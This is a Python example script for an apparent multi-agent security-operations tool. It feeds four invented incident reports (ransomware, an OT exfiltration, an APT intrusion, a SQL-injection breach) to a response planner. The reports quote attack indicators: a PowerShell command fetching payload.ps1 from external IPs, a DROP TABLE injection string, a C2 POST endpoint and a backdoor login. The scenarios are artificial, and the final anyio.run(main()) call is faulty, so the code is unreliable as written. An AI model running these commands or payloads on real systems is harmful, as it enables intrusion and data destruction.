#!/usr/bin/env python3
"""
SOC Multi-Agent Team - Quick Start Examples
Demonstrates common incident response scenarios
"""

import anyio
from soc_multi_agent_team import handle_security_incident


async def example_ransomware_incident():
    """Example: Ransomware Attack Detection and Response"""

    print("\n" + "="*80)
    print("EXAMPLE 1: RANSOMWARE INCIDENT - RYUK")
    print("="*80 + "\n")

    incident = """
    CRITICAL INCIDENT: Ransomware detected on multiple servers

    Alert Details:
    - Detection Time: 2024-03-13 14:30:00 UTC
    - Affected Systems:
      * ACCNT-FILE-SRV-01 (192.168.10.50) - Accounting file server
      * HR-DB-01 (192.168.10.75) - HR database server
      * FINANCE-WS-12 (192.168.10.120) - Finance workstation
    - Ransomware: .RYUK extension on encrypted files
    - Data Impact: ~5TB of critical business data encrypted
    - Initial Infection Vector: Suspected spear-phishing email to HR
    - Affected User: john.doe@company.com (HR department)
    - First Encrypted File: 14:15 UTC
    - Detection Method: File extension monitoring alert
    - Backup Status: Last backup 12 hours ago (clean)

    Initial Timeline:
    - 13:45 UTC: Phishing email received (suspicious invoice)
    - 14:10 UTC: Email link clicked by user
    - 14:15 UTC: First file encrypted detected
    - 14:30 UTC: Alert triggered (50+ files encrypted)

    Available Resources:
    - SIEM logs: /var/log/siem/events_2024-03-13.log
    - Network capture: /tmp/captures/network_2024-03-13.pcap
    - Endpoint logs: /var/log/endpoints/
    - Email gateway logs: /var/log/email/
    """

    result = await handle_security_incident(
        incident_description=incident,
        incident_context={
            "affected_subnet": "192.168.10.0/24",
            "backup_location": "/backups/",
            "incident_number": "INC-2024-001234",
            "affected_department": "Finance and HR"
        },
        permission_mode="plan"
    )

    if result:
        print("\n[INCIDENT RESPONSE]")
        print(result[:2000] + "..." if len(result) > 2000 else result)


async def example_ot_breach():
    """Example: Operational Technology Network Compromise"""

    print("\n" + "="*80)
    print("EXAMPLE 2: OT NETWORK BREACH - DATA EXFILTRATION")
    print("="*80 + "\n")

    incident = """
    CRITICAL INCIDENT: Suspicious activity detected on critical OT network

    Alert Details:
    - Detection Time: 2024-03-12 03:45:00 UTC
    - Affected System: PLC-SCADA-NODE-7 (10.0.50.25)
    - System Type: Critical infrastructure SCADA controller (PLCv7)
    - Severity: CRITICAL (OT/ICS compromise)

    Network Activity:
    - Destination IP: 185.220.101.45 (Tor exit node - Russia)
    - Protocol: HTTPS (port 443)
    - Data Transferred: 150MB outbound (4 hours)
    - Transfer Start: 2024-03-11 23:45 UTC
    - Transfer End: 2024-03-12 03:45 UTC
    - Pattern: Consistent 10MB every 10 minutes

    System Context:
    - OT Network: Air-gapped (should not have internet)
    - Last Maintenance: 2024-02-15 by third-party vendor
    - System Uptime: 127 days (unusual reboot 2024-03-10)
    - Access Credentials: No recent authentication logs
    - Network Config: Air-gap firewall rules not active

    Risk Assessment:
    - Safety Systems: Might be affected
    - Real-time Controls: 50+ active PLC connections
    - Industrial Process: Running critical chemical processing
    - RTO Requirement: 4 hours max downtime

    Available Actions:
    - Full isolation (kills active processes)
    - Partial containment (block exfiltration)
    - Forensic capture (preserve evidence)
    """

    result = await handle_security_incident(
        incident_description=incident,
        incident_context={
            "ot_network": "10.0.50.0/24",
            "safety_systems": "Emergency stop integrated",
            "process_type": "Chemical processing (running)",
            "historical_alerts": "/logs/ot_historical.log",
            "vendor_access_logs": "/logs/vendor_access/"
        },
        permission_mode="plan"
    )

    if result:
        print("\n[INCIDENT RESPONSE]")
        print(result[:2000] + "..." if len(result) > 2000 else result)


async def example_apt_intrusion():
    """Example: Advanced Persistent Threat (APT) Intrusion"""

    print("\n" + "="*80)
    print("EXAMPLE 3: APT INTRUSION - LATERAL MOVEMENT DETECTED")
    print("="*80 + "\n")

    incident = """
    HIGH PRIORITY INCIDENT: Advanced Persistent Threat indicators detected

    Initial Detection:
    - Detection Vector: Endpoint Detection and Response (EDR) anomaly
    - Detection Time: 2024-03-13 08:15:00 UTC
    - Alert: Unusual process execution pattern on WORKSTATION-2847
    - User Context: admin service account (CORP\\svc_admin_backup)

    Suspicious Activity:
    - Suspicious Process: powershell.exe spawning multiple children
    - Command: "Invoke-WebRequest http://185.220.101.{45-48}/payload.ps1"
    - Parent Process: explorer.exe (unusual parent for powershell)
    - Execution Time: 2024-03-13 08:10 UTC
    - Execution Account: CORP\\svc_admin_backup (privileged)

    Lateral Movement Indicators:
    - Service Account Usage: Backup admin account showing unusual activity
    - Network Connections: Multiple RDP connections to sensitive servers:
      * DATABASE-PROD-01 (172.16.10.50)
      * MAIL-EXCHANGE-01 (172.16.10.75)
      * FILESERVER-CORP (172.16.10.100)
    - Timing: All connections within 30 minutes of initial compromise
    - Persistence: Scheduled task created: "Windows Update Service"

    Possible Vectors:
    - Initial access: Compromised service account credentials
    - OR Initial access: Supply chain compromise (recent software update)
    - Timeline: Activity suggests 48+ hours of undetected presence

    MITRE ATT&CK Likely Tactics:
    - Initial Access: Phishing or supply chain
    - Persistence: Scheduled tasks, service installation
    - Privilege Escalation: Already elevated (admin account)
    - Defense Evasion: Living-off-the-land (PowerShell, Windows built-ins)
    - Lateral Movement: Admin credentials across network
    - Collection: Possible data staging on sensitive servers
    - Command and Control: External IP, likely C2

    Available Evidence:
    - Endpoint logs: /var/log/edr/alerts/
    - Network PCAP: /tmp/traffic_2024-03-13.pcap
    - Process memory dumps: /tmp/memory_dumps/
    - Email gateway logs: /var/log/email/ (check source)
    - Authentication logs: /var/log/security/auth.log
    """

    result = await handle_security_incident(
        incident_description=incident,
        incident_context={
            "affected_accounts": ["CORP\\svc_admin_backup"],
            "sensitive_servers": ["DATABASE-PROD-01", "MAIL-EXCHANGE-01", "FILESERVER-CORP"],
            "edr_agent": "CrowdStrike",
            "siem_system": "Splunk Enterprise",
            "threat_feeds": ["OTX", "Shodan", "AlienVault"],
            "incident_priority": "CRITICAL"
        },
        permission_mode="plan"
    )

    if result:
        print("\n[INCIDENT RESPONSE]")
        print(result[:2000] + "..." if len(result) > 2000 else result)


async def example_web_application_attack():
    """Example: Web Application Attack and Data Breach"""

    print("\n" + "="*80)
    print("EXAMPLE 4: WEB APPLICATION ATTACK - SQL INJECTION")
    print("="*80 + "\n")

    incident = """
    HIGH INCIDENT: Web application compromise and data exfiltration

    Attack Overview:
    - Target: Customer portal application (production.company.com)
    - Attack Type: SQL Injection → Remote Code Execution
    - Detection Method: WAF alert + IDS signature
    - Time Detected: 2024-03-13 16:22 UTC
    - Estimated Breach Time: Unknown (potentially 48+ hours)

    Attack Details:
    - Vulnerability: Unsanitized user input in search parameter
    - SQL Injection Payload: '; DROP TABLE users;--
    - Web Server: Apache 2.4.41 (potentially vulnerable)
    - Backend: PostgreSQL 12.x
    - Attacker Origin: 203.0.113.{1-10}/24 (multiple IPs, likely botnet)

    Evidence of Exploitation:
    - WAF Logs: 412 SQL injection attempts before successful bypass
    - Web Server Access Log: Successful injection at 2024-03-10 09:15:03 UTC
    - Database Logs: Unusual SELECT statements accessing users, payments, PII
    - Data Exfiltration:
      * User table: 250,000 records exported (names, emails, hashed passwords)
      * Payment data: 50,000 records (card last 4, amounts, dates)
      * Personal Information: 100,000 records (SSN, phone, addresses)
    - Upload Location: /tmp/upload_TIMESTAMP hidden files

    Post-Exploitation Activity:
    - Attacker: Created backdoor user account (admin:P@ssw0rd123)
    - Persistence: Modified application code in /var/www/html/
    - C2 Communication: HTTP POST to 203.0.113.5:8080/update
    - Data Staging: Compressed PII to /tmp/export.tar.gz

    Current Status:
    - Application Status: Still running (vulnerable)
    - Data Integrity: Unknown (potential modification/deletion)
    - User Impact: ~400,000 customers potentially affected
    - Compliance: GDPR/CCPA notification required
    """

    result = await handle_security_incident(
        incident_description=incident,
        incident_context={
            "web_server_logs": "/var/log/apache2/access.log",
            "database_audit_logs": "/var/log/postgresql/postgresql.log",
            "waf_logs": "/var/log/modsecurity/audit.log",
            "affected_customers": 400000,
            "breach_type": "PII + Payment Data",
            "compliance_requirements": "GDPR, CCPA, PCI-DSS",
            "notification_deadline_days": 30
        },
        permission_mode="plan"
    )

    if result:
        print("\n[INCIDENT RESPONSE]")
        print(result[:2000] + "..." if len(result) > 2000 else result)


async def main():
    """Run all examples"""

    import sys

    examples = {
        "1": ("Ransomware", example_ransomware_incident),
        "2": ("OT Breach", example_ot_breach),
        "3": ("APT Intrusion", example_apt_intrusion),
        "4": ("Web App Attack", example_web_application_attack),
    }

    print("\n" + "="*80)
    print("SOC MULTI-AGENT TEAM - QUICK START EXAMPLES")
    print("="*80)

    if len(sys.argv) > 1:
        example_id = sys.argv[1]
        if example_id in examples:
            print(f"\nRunning: {examples[example_id][0]}")
            await examples[example_id][1]()
        else:
            print(f"[!] Invalid example ID. Choose from: {', '.join(examples.keys())}")
    else:
        print("\nUsage: python soc_quickstart.py [EXAMPLE_ID]")
        print("\nAvailable Examples:")
        for id, (name, _) in examples.items():
            print(f"  {id}: {name}")
        print(f"\nExample: python soc_quickstart.py 1")


if __name__ == "__main__":
    anyio.run(main())
